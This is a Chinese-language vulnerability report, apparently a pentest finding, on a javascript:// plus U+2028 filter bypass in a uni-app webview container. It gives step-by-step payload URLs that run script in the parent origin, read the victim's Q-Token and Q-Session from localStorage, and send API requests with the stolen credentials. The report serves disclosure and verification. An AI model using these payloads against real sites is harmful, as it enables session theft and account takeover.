# uni-app webview 容器 ?url= 的 javascript:// 协议绕过 → 同源 JS 执行与会话劫持

## 原理
容器页 `/#/pages/webview/index?url=` 的逻辑：

```js
// 过滤器：凡是「带协议」的 scheme 一律按站内路由处理
pe = /^([a-z-]+:)?\/\//i;
if (pe.test(url)) return e;

// webview chunk：解码后直接作为 iframe src
iframe.src = decodeURIComponent(a.url);
```

过滤正则要求冒号后**紧跟 `//`**。构造 `javascript://<U+2028><JS>` 时：

- 前端判定命中 `//` → 当作普通字符串处理（未命中拦截分支）；
- `%E2%80%A8` 经两层 URL 解码后仍是 U+2028（行分隔符）；
- JS 引擎把 U+2028 视为换行，于是 `<JS>` 跳出 `//` 注释并被求值。

iframe 继承父页起源（同源），因此可读父页 `localStorage` 的 `Q-Token` / `Q-Session`。

## 前置
1. 受害者已登录 H5 端，`m2` 起源 localStorage 中存在 `Q-Token`（+`Q-Session`）。
2. 受害者访问攻击者构造的上述链接（hash 路由，无需服务端交互）。

## 复现步骤

### 0) 确认容器页由该构建提供
```http
GET / HTTP/1.1
Host: <HOST>
```
→ 200，uni-app SPA（`index--<hash>.js`）；grep 到 `pe=/^([a-z-]+:)?\/\//i` 与
`decodeURIComponent(a.url)` 赋值 iframe src。

### 1) 最小证明（父页 title 被改）
浏览器地址栏：
```text
https://<HOST>/#/pages/webview/index?url=javascript%253A%252F%252F%2525E2%252580%2525A8parent.document.title='Q0'
```
DOM：
```html
<iframe src="javascript://%E2%80%A8parent.document.title='Q0'">
```
父页 `document.title` 由默认标题变为 `Q0`。

### 2) 读取父页会话
```text
url=javascript%253A%252F%252F%2525E2%252580%2525A8parent.document.body.setAttribute('data-t',String(parent.localStorage.getItem('Q-Token')))
```
父页 body 出现 `data-t=<受害者 Q-Token>`；`Q-Session` 同法可读（`localStorage.length` 可先探测）。

### 3) 用窃得凭证代发请求（会话劫持）
```text
url=javascript%253A%252F%252F%2525E2%252580%2525A8fetch('https://api.<DOMAIN>/user/self',{headers:{'Q-Token':parent.localStorage.getItem('Q-Token'),'Q-Session':parent.localStorage.getItem('Q-Session'),'Q-Device':'mobile-shop'}})
```
抓包可见 `q-token: <受害者 token>`、`q-session: <受害者 session>`。
（本例因 URL 相对解析成 `m2/https//api...` 响应 Not Found，但「带受害者凭证的请求已发出」成立；
换用同源相对路径或先覆写 base 即可拿到业务响应。）

### 4) 对照组（证明绕过点）
```text
url=javascript:document.title='x'     # 无 '//'
```
→ 被判为路由相对路径，不执行。差异点正是 `//` + U+2028。

### 5) postMessage 桥（次要面）
跨源 `data:` iframe 发
`{type:'WEB_INVOKE_APPSERVICE',data:{name:'navigateTo',arg:{url:'/pages/main/index'}}}`
→ 父页 hash 变为 `#/`（无 origin 校验）；但外站 URL（`https://...`、`//...`）被 vue-router 拒绝，
`name='postMessage'`/错误 type 无效果，父页无回传消息 → **不泄露 token**，仅导航操纵。

## 判据
- 成立：`javascript://%E2%80%A8<JS>` 在 iframe 中执行并影响父页 DOM。
- 不成立：`javascript:` 被协议白名单拦下，或 U+2028 被再次编码成字面文本。
- 必须做「无 `//`」对照组，否则无法归因到协议绕过而非其他 sink。

## 失败时的常见原因
1. url 只做一层或三层 URL 编码 → `%E2%80%A8` 不能还原成 U+2028。
2. 目标前端新版改成协议白名单（如只允许 http/https）→ 本条失效。
3. 用 curl 只看 HTML 就下结论 → hash 路由内容由 JS 渲染，必须真实浏览器。
4. 父页 localStorage 为空（未登录/换了 origin）→ 读不到 Q-Token，看似不成立。

## 影响
- 同源任意 JS 执行；可读 `Q-Token`/`Q-Session` 等非 HttpOnly 会话凭证。
- 携受害者凭证调用业务 API → 账号接管面。
- 交付形态为一条链接（hash 路由），无需服务端交互，钓鱼/客服投递成本低。